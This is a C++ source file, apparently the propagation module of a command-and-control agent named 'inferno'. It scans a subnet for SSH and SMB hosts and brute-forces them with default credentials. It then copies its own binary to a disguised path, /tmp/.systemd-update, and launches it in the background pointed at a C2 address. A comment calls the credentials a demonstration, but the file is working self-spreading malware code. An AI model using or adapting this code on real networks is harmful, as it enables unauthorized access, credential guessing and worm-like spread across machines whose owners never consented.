#include "../include/Propagator.hpp"
#include "../include/ShellExecutor.hpp"
#include <sstream>
#include <cstdlib>
#include <vector>
#if defined(__APPLE__)
#include <mach-o/dyld.h>
#include <limits.h>
#endif

namespace inferno {

namespace {

// Shared SSH options for all sshpass-driven remote commands.
constexpr const char* kSshOptions = "-o StrictHostKeyChecking=no -o ConnectTimeout=";

// Remote path where the agent replica is uploaded and executed.
constexpr const char* kRemoteAgentPath = "/tmp/.systemd-update";

} // namespace

Propagator::Result Propagator::execute(Command cmd, const std::string& target,
                                       const std::string& c2_ip, uint16_t c2_port) {
    switch (cmd) {
        case Command::SCAN:
            return scan();
        case Command::BRUTE:
            return brute(target);
        case Command::DEPLOY:
            return deploy(target, c2_ip, c2_port);
    }
    return {false, "Unknown command"};
}

Propagator::Result Propagator::scan() {
    ShellExecutor shell;
    std::stringstream output;

    // ARP scan on Docker subnet using standard system tools
    std::string cmd = "arp-scan " + std::string(DEFAULT_SUBNET) + " 2>/dev/null || "
                      "nmap -sn " + std::string(DEFAULT_SUBNET) + " 2>/dev/null || "
                      "ping -c 1 -W 1 172.17.0.1 2>/dev/null; "
                      "echo '---'; "
                      "arp -a 2>/dev/null || arp 2>/dev/null || true";

    ShellExecutor::Result result = shell.execute(cmd);

    // Port scan common ports on discovered hosts
    std::string port_scan = "for ip in $(arp -a 2>/dev/null | awk '{print $2}' | tr -d '()' || "
                            "echo '172.17.0.1'); do "
                            "  for port in 22 445; do "
                            "    nc -z -w 1 \"$ip\" \"$port\" 2>/dev/null && "
                            "    echo \"$ip:$port open\"; "
                            "  done; "
                            "done 2>/dev/null || true";

    ShellExecutor::Result ports = shell.execute(port_scan);

    output << result.output << "\n" << ports.output;
    return {result.success, output.str()};
}

Propagator::Result Propagator::brute(const std::string& target) {
    ShellExecutor shell;
    std::stringstream output;

    // Hardcoded credential pairs for demonstration
    const std::vector<std::pair<std::string, std::string>> creds = {
        {"root", "root"},
        {"root", "admin"},
        {"admin", "admin"},
        {"admin", "password"},
        {"user", "user"},
        {"test", "test"},
    };

    for (const auto& [user, pass] : creds) {
        // SSH brute
        {
            std::string cmd = "SSHPASS=" + pass + " sshpass -e ssh " + kSshOptions +
                              "3 " + user + "@" + target +
                              " 'id' 2>/dev/null";
            ShellExecutor::Result r = shell.execute(cmd);
            if (r.success) {
                output << "[SSH] " << user << ":" << pass << " @ " << target
                       << " — SUCCESS\n" << r.output << "\n";
                return {true, output.str()};
            }
        }

        // SMB brute
        {
            std::string cmd = "smbclient -L //" + target +
                              " -U " + user + "%" + pass +
                              " -N -t 3 2>/dev/null";
            ShellExecutor::Result r = shell.execute(cmd);
            if (r.success && r.output.find("NT_STATUS") == std::string::npos) {
                output << "[SMB] " << user << ":" << pass << " @ " << target
                       << " — SUCCESS\n" << r.output << "\n";
                return {true, output.str()};
            }
        }
    }

    output << "No valid credentials found for " << target;
    return {false, output.str()};
}

Propagator::Result Propagator::deploy(const std::string& target,
                                      const std::string& c2_ip, uint16_t c2_port) {
    ShellExecutor shell;
    std::stringstream output;

    // Resolve own binary path for propagation
    std::string self_path;
#ifdef __linux__
    self_path = "/proc/self/exe";
#elif defined(__APPLE__)
    {
        char path_buf[PATH_MAX];
        uint32_t size = sizeof(path_buf);
        if (_NSGetExecutablePath(path_buf, &size) == 0) {
            char* resolved = realpath(path_buf, nullptr);
            if (resolved) {
                self_path = resolved;
                free(resolved);
            } else {
                self_path = path_buf;
            }
        }
    }
#else
    self_path = "inferno_client.exe";
#endif

    // Discover SSH credentials first
    Result brute_result = brute(target);
    if (!brute_result.success) {
        output << "Deploy failed: no credentials for " << target << "\n";
        return {false, output.str()};
    }

    // Extract username from brute output
    // Format: [SSH] user:pass @ target — SUCCESS
    std::string brute_out = brute_result.output;
    auto ssh_marker = brute_out.find("[SSH]");
    if (ssh_marker == std::string::npos) {
        output << "Deploy failed: no SSH credential found\n";
        return {false, output.str()};
    }

    // Parse user:pass from brute output
    std::string user, pass;
    auto colon = brute_out.find(':', ssh_marker + 5);
    auto space = brute_out.find(' ', colon + 1);
    user = brute_out.substr(ssh_marker + 5, colon - ssh_marker - 5);
    pass = brute_out.substr(colon + 1, space - colon - 1);

    // Upload agent via SCP
    {
        std::string cmd = "SSHPASS=" + pass + " sshpass -e scp " + kSshOptions +
                          "10 "
                          "\"" + self_path + "\" "
                          + user + "@" + target + ":" + kRemoteAgentPath + " 2>/dev/null";
        ShellExecutor::Result r = shell.execute(cmd);
        output << "[SCP] " << (r.success ? "OK" : "FAILED") << "\n";
        if (!r.success) {
            return {false, output.str()};
        }
    }

    // Execute remotely via SSH
    {
        std::string cmd = buildRemoteExecCmd(user, pass, target,
                                             kRemoteAgentPath,
                                             c2_ip, c2_port);
        ShellExecutor::Result r = shell.execute(cmd);
        output << "[SSH_EXEC] " << (r.success ? "OK" : "FAILED") << "\n";
        return {r.success, output.str()};
    }
}

std::string Propagator::buildRemoteExecCmd(const std::string& user,
                                           const std::string& pass,
                                           const std::string& target,
                                           const std::string& remote_path,
                                           const std::string& c2_ip,
                                           uint16_t c2_port) {
    return "SSHPASS=" + pass + " sshpass -e ssh " + kSshOptions +
           "10 " + user + "@" + target +
           " 'chmod +x " + remote_path + " && nohup " + remote_path + " " +
           c2_ip + " " + std::to_string(c2_port) + " >/dev/null 2>&1 &' 2>/dev/null";
}

} // namespace inferno
